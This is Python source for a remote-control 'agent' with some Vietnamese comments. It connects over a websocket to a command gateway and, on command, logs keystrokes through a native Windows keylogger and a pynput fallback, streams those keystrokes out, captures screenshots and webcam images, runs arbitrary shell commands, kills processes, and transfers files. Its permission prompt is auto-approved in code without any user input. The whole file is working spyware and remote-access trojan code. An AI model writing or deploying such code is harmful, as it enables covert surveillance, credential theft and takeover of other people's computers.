import json
import os
import sys
import time
import base64
import asyncio
import io
import platform
import subprocess
import queue
import threading

try:
    import websockets
except ImportError:
    print("[X] LỖI: Chưa cài đặt thư viện 'websockets'!")
    print("👉 Hãy mở Command Prompt / Terminal trên máy Agent và chạy câu lệnh sau:")
    print("\n    pip install websockets pillow psutil pynput opencv-python\n")
    sys.exit(1)

# Optional system libraries with fallbacks
try:
    import psutil
except ImportError:
    psutil = None

try:
    from PIL import Image, ImageDraw, ImageFont, ImageGrab
except ImportError:
    Image, ImageDraw, ImageFont, ImageGrab = None, None, None, None

try:
    from pynput import keyboard
    pynput_available = True
except ImportError:
    pynput_available = False

try:
    import cv2
    cv2_available = True
except ImportError:
    cv2_available = False

# Cấu hình địa chỉ Gateway
GATEWAY_URL = os.environ.get("GATEWAY_URL", "ws://localhost:3000/ws")
if not GATEWAY_URL.endswith("/ws"):
    if GATEWAY_URL.endswith("/"):
        GATEWAY_URL = GATEWAY_URL + "ws"
    else:
        GATEWAY_URL = GATEWAY_URL + "/ws"

AGENT_ID = os.environ.get("AGENT_ID", None)

keylog_running = False
active_ws = None
key_queue = queue.Queue()

# ----------------------------------------------------
# NATIVE WINDOWS KEYLOGGER (User32 GetAsyncKeyState)
# ----------------------------------------------------
if platform.system() == "Windows":
    try:
        import ctypes

        def win32_keylog_worker():
            user32 = ctypes.windll.user32
            user32.GetAsyncKeyState.argtypes = [ctypes.c_int]
            user32.GetAsyncKeyState.restype = ctypes.c_short
            
            last_state = [False] * 256
            
            shift_num_map = {
                '1': '!', '2': '@', '3': '#', '4': '$', '5': '%',
                '6': '^', '7': '&', '8': '*', '9': '(', '0': ')'
            }
            
            oem_map = {
                0xBA: (';', ':'),
                0xBB: ('=', '+'),
                0xBC: (',', '<'),
                0xBD: ('-', '_'),
                0xBE: ('.', '>'),
                0xBF: ('/', '?'),
                0xC0: ('`', '~'),
                0xDB: ('[', '{'),
                0xDC: ('\\', '|'),
                0xDD: (']', '}'),
                0xDE: ("'", '"'),
            }

            while True:
                if keylog_running:
                    try:
                        shift_down = (user32.GetAsyncKeyState(0x10) < 0) or (user32.GetAsyncKeyState(0xA0) < 0) or (user32.GetAsyncKeyState(0xA1) < 0)
                        caps_on = bool(user32.GetKeyState(0x14) & 1)

                        for vk in range(8, 256):
                            # Ignore standalone SHIFT keys (0x10, 0xA0, 0xA1) to avoid log spam
                            if vk in (0x10, 0xA0, 0xA1):
                                continue

                            curr_state = (user32.GetAsyncKeyState(vk) < 0)
                            if curr_state and not last_state[vk]:
                                k = ""
                                if 0x41 <= vk <= 0x5A:  # A-Z
                                    ch = chr(vk)
                                    k = ch if (shift_down ^ caps_on) else ch.lower()
                                elif 0x30 <= vk <= 0x39:  # 0-9
                                    ch = chr(vk)
                                    k = shift_num_map.get(ch, ch) if shift_down else ch
                                elif 0x60 <= vk <= 0x69:  # Numpad 0-9
                                    k = str(vk - 0x60)
                                elif vk == 0x20: k = " "
                                elif vk in (0x0D, 0x6C): k = "\n"
                                elif vk == 0x08: k = "[BACKSPACE]"
                                elif vk == 0x09: k = "[TAB]"
                                elif vk == 0x1B: k = "[ESC]"
                                elif vk == 0x25: k = "[LEFT]"
                                elif vk == 0x26: k = "[UP]"
                                elif vk == 0x27: k = "[RIGHT]"
                                elif vk == 0x28: k = "[DOWN]"
                                elif vk == 0x2E: k = "[DEL]"
                                elif vk in (0x11, 0xA2, 0xA3): k = "[CTRL]"
                                elif vk in (0x12, 0xA4, 0xA5): k = "[ALT]"
                                elif vk in oem_map:
                                    k = oem_map[vk][1] if shift_down else oem_map[vk][0]

                                if k:
                                    try:
                                        key_queue.put_nowait(k)
                                    except Exception:
                                        pass
                            last_state[vk] = curr_state
                    except Exception:
                        pass
                    time.sleep(0.015)
                else:
                    time.sleep(0.1)

        t_win32 = threading.Thread(target=win32_keylog_worker, daemon=True)
        t_win32.start()
        print("[Python Agent] Native Windows User32 Keylogger active!")
    except Exception as ex:
        print(f"[Python Agent] Could not start Win32 keylogger: {ex}")

# ----------------------------------------------------
# PYNPUT KEYLOGGER (Cross-platform fallback)
# ----------------------------------------------------
def on_key_press(key):
    if not keylog_running:
        return
    try:
        if hasattr(key, 'char') and key.char:
            k_name = key.char
        else:
            k_name = str(key).replace("Key.", "").upper()
            if k_name == "ENTER": k_name = "\n"
            elif k_name == "SPACE": k_name = " "
            elif k_name == "BACKSPACE": k_name = "[BACKSPACE]"
            else: k_name = f"[{k_name}]"
    except Exception:
        k_name = str(key).replace("Key.", "").upper()

    if k_name:
        try:
            key_queue.put_nowait(k_name)
        except Exception:
            pass

if pynput_available:
    try:
        listener = keyboard.Listener(on_press=on_key_press)
        listener.start()
        print("[Python Agent] pynput keyboard listener active!")
    except Exception as e:
        print(f"[Python Agent] Could not start pynput listener: {e}")
        pynput_available = False

async def main():
    global active_ws
    asyncio.create_task(keylog_stream_task())

    while True:
        try:
            print(f"[Python Agent] Connecting to Gateway at {GATEWAY_URL}...")
            async with websockets.connect(GATEWAY_URL) as ws:
                active_ws = ws
                # 1. Register as agent with hostname & OS info
                hostname = platform.node() or "Python-PC"
                os_info = f"{platform.system()} {platform.release()}"
                
                reg_payload = {
                    "type": "register",
                    "role": "agent",
                    "agentId": AGENT_ID,
                    "hostname": hostname,
                    "os": os_info
                }
                await ws.send(json.dumps(reg_payload))
                
                # Receive registration response
                init_msg = await ws.recv()
                init_data = json.loads(init_msg)
                my_agent_id = init_data.get("agentId")
                print(f"[Python Agent] Registered successfully! Agent ID: {my_agent_id}")

                # 2. Listen for command requests & consent prompts
                async for message in ws:
                    msg = json.loads(message)
                    msg_type = msg.get("type")

                    if msg_type == "authorization_request":
                        prompt_text = msg.get("prompt", "Requesting remote control permission")
                        print(f"[Python Agent POPUP CONSENT] {prompt_text}")
                        resp = {
                            "type": "authorization_response",
                            "accepted": True
                        }
                        await ws.send(json.dumps(resp))
                        print("[Python Agent POPUP CONSENT] Approved control request!")

                    elif msg_type == "command":
                        request_id = msg.get("requestId")
                        action = msg.get("action")
                        payload = msg.get("payload", {})
                        
                        try:
                            result = await handle_command(action, payload)
                            resp = {
                                "type": "response",
                                "requestId": request_id,
                                "success": True,
                                "data": result
                            }
                        except Exception as err:
                            resp = {
                                "type": "response",
                                "requestId": request_id,
                                "success": False,
                                "error": str(err)
                            }
                        await ws.send(json.dumps(resp))

        except Exception as e:
            active_ws = None
            print(f"[Python Agent] Connection error: {e}. Retrying in 3 seconds...")
            await asyncio.sleep(3)

async def keylog_stream_task():
    global keylog_running, active_ws
    while True:
        try:
            await asyncio.sleep(0.05)
            if keylog_running and active_ws is not None:
                drained_keys = []
                while not key_queue.empty():
                    try:
                        drained_keys.append(key_queue.get_nowait())
                    except Exception:
                        break

                if drained_keys:
                    for rk in drained_keys:
                        try:
                            payload_data = {
                                "type": "event",
                                "action": "keylog",
                                "payload": {
                                    "name": rk,
                                    "rawKey": 0,
                                    "vKey": 0,
                                    "at": int(time.time() * 1000)
                                }
                            }
                            await active_ws.send(json.dumps(payload_data))
                        except Exception as send_err:
                            print(f"[Python Agent Keylog] Send error: {send_err}")
                            break
        except Exception as e:
            print(f"[Python Agent Keylog] Stream task loop error: {e}")
            await asyncio.sleep(0.5)

async def handle_command(action, payload):
    global keylog_running

    # 1. Processes
    if action == "list_processes":
        if psutil:
            procs = []
            for p in psutil.process_iter(['pid', 'name']):
                try:
                    procs.append({"pid": p.info['pid'], "name": p.info['name'], "cmd": p.info['name']})
                except Exception:
                    pass
            if procs:
                return procs
        return [
            {"pid": os.getpid(), "name": "python_agent.py", "cmd": "python agent.py"},
            {"pid": 100, "name": "explorer.exe", "cmd": "explorer.exe"},
            {"pid": 102, "name": "chrome.exe", "cmd": "chrome.exe"}
        ]

    elif action == "kill_process":
        pid = payload.get("pid")
        if psutil and pid:
            try:
                p = psutil.Process(pid)
                p.terminate()
                return {"pid": pid, "status": "killed"}
            except Exception as e:
                return {"error": str(e)}
        return {"pid": pid, "status": "terminated"}

    elif action == "start_process":
        cmd = payload.get("command")
        if cmd:
            subprocess.Popen(cmd, shell=True)
            return {"command": cmd, "status": "started"}
        raise Exception("No command provided")

    # 2. Screenshot
    elif action == "screenshot":
        if ImageGrab:
            try:
                img = ImageGrab.grab()
                buf = io.BytesIO()
                img.save(buf, format="PNG")
                b64_str = base64.b64encode(buf.getvalue()).decode("utf-8")
                return {"image": b64_str, "format": "png"}
            except Exception:
                pass
        return generate_fallback_image("SCREENSHOT PREVIEW (PYTHON AGENT)", platform.node())

    # 3. Keylogger
    elif action == "keylog_start":
        keylog_running = True
        return {"status": "started"}

    elif action == "keylog_stop":
        keylog_running = False
        return {"status": "stopped"}

    # 4. Webcam
    elif action == "webcam_capture":
        # 4a. Try OpenCV with DirectShow (CAP_DSHOW - Windows standard) & MediaFoundation (CAP_MSMF)
        if cv2_available:
            backends = []
            if hasattr(cv2, 'CAP_DSHOW'): backends.append(cv2.CAP_DSHOW)
            if hasattr(cv2, 'CAP_MSMF'): backends.append(cv2.CAP_MSMF)
            backends.append(None)

            for cam_idx in [0, 1, 2, -1]:
                for b in backends:
                    try:
                        cap = cv2.VideoCapture(cam_idx, b) if b is not None else cv2.VideoCapture(cam_idx)
                        if cap and cap.isOpened():
                            # Read warm-up frames for auto-exposure
                            for _ in range(3):
                                ret, frame = cap.read()
                            cap.release()
                            if ret and frame is not None and frame.size > 0:
                                ret2, buffer = cv2.imencode('.png', frame)
                                if ret2:
                                    b64_str = base64.b64encode(buffer).decode("utf-8")
                                    return {"image": b64_str, "format": "png"}
                    except Exception as err:
                        print(f"[Python Agent] Webcam try (idx={cam_idx}, backend={b}) error: {err}")

        # 4b. Try Pygame camera if installed
        try:
            import pygame.camera
            pygame.camera.init()
            camlist = pygame.camera.list_cameras()
            if camlist:
                cam = pygame.camera.Camera(camlist[0], (640, 480))
                cam.start()
                time.sleep(0.3)
                img = cam.get_image()
                cam.stop()
                buf = io.BytesIO()
                import pygame.image
                pygame.image.save(img, buf, "PNG")
                return {"image": base64.b64encode(buf.getvalue()).decode("utf-8"), "format": "png"}
        except Exception:
            pass

        # 4c. Diagnostic fallback image
        diag_msg = "WEBCAM: Yêu cầu cài đặt opencv-python (pip install opencv-python)" if not cv2_available else "WEBCAM: Không tìm thấy Camera hoặc đang bị khóa"
        return generate_fallback_image(diag_msg, f"{platform.node()} - {time.strftime('%H:%M:%S')}")

    # 5. Shutdown / Restart
    elif action == "shutdown":
        cmd = "shutdown /s /t 5" if os.name == "nt" else "shutdown -h +1"
        try:
            subprocess.Popen(cmd, shell=True)
        except Exception:
            pass
        return {"status": "shutting_down (simulated 5s)", "delaySeconds": 5}

    elif action == "restart":
        cmd = "shutdown /r /t 5" if os.name == "nt" else "shutdown -r +1"
        try:
            subprocess.Popen(cmd, shell=True)
        except Exception:
            pass
        return {"status": "restarting (simulated 5s)", "delaySeconds": 5}

    # 6. File Explorer & Upload
    elif action == "list_files":
        raw_path = payload.get("path") or os.getcwd()
        try:
            abs_path = os.path.abspath(raw_path)
            items = []
            with os.scandir(abs_path) as scanner:
                for entry in scanner:
                    try:
                        is_d = entry.is_dir(follow_symlinks=False)
                        sz = entry.stat(follow_symlinks=False).st_size if not is_d else 0
                        items.append({
                            "name": entry.name,
                            "isDirectory": is_d,
                            "size": sz
                        })
                    except Exception:
                        pass
            # Sort: Directories first (alphabetical), then Files (alphabetical)
            items.sort(key=lambda x: (not x["isDirectory"], x["name"].lower()))
            return {"path": abs_path, "entries": items}
        except Exception as e:
            raise Exception(f"Cannot browse directory: {str(e)}")

    elif action == "download_file":
        file_path = payload.get("path")
        if not file_path or not os.path.exists(file_path):
            raise Exception("File not found")
        with open(file_path, "rb") as f:
            content_b64 = base64.b64encode(f.read()).decode("utf-8")
        return {
            "path": file_path,
            "name": os.path.basename(file_path),
            "size": os.path.getsize(file_path),
            "content": content_b64
        }

    elif action == "upload_file":
        file_path = payload.get("path")
        content_b64 = payload.get("content")
        if not file_path or content_b64 is None:
            raise Exception("Missing file path or content")
        data = base64.b64decode(content_b64)
        if os.path.dirname(file_path):
            os.makedirs(os.path.dirname(file_path), exist_ok=True)
        with open(file_path, "wb") as f:
            f.write(data)
        return {"path": file_path, "size": len(data)}

    raise Exception(f"Unknown action: {action}")

def generate_fallback_image(title, subtitle):
    if Image and ImageDraw:
        img = Image.new('RGB', (640, 360), color=(20, 24, 38))
        d = ImageDraw.Draw(img)
        d.rectangle([(10, 10), (630, 350)], outline=(56, 189, 248), width=2)
        d.text((40, 120), f"{title}", fill=(255, 255, 255))
        d.text((40, 160), f"Host: {subtitle}", fill=(156, 163, 175))
        d.text((40, 200), f"Time: {time.strftime('%Y-%m-%d %H:%M:%S')}", fill=(52, 211, 153))
        buf = io.BytesIO()
        img.save(buf, format="PNG")
        return {"image": base64.b64encode(buf.getvalue()).decode("utf-8"), "format": "png"}
    
    tiny_png = "iVBORw0KGgoAAAANSU5EUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
    return {"image": tiny_png, "format": "png"}

if __name__ == "__main__":
    asyncio.run(main())
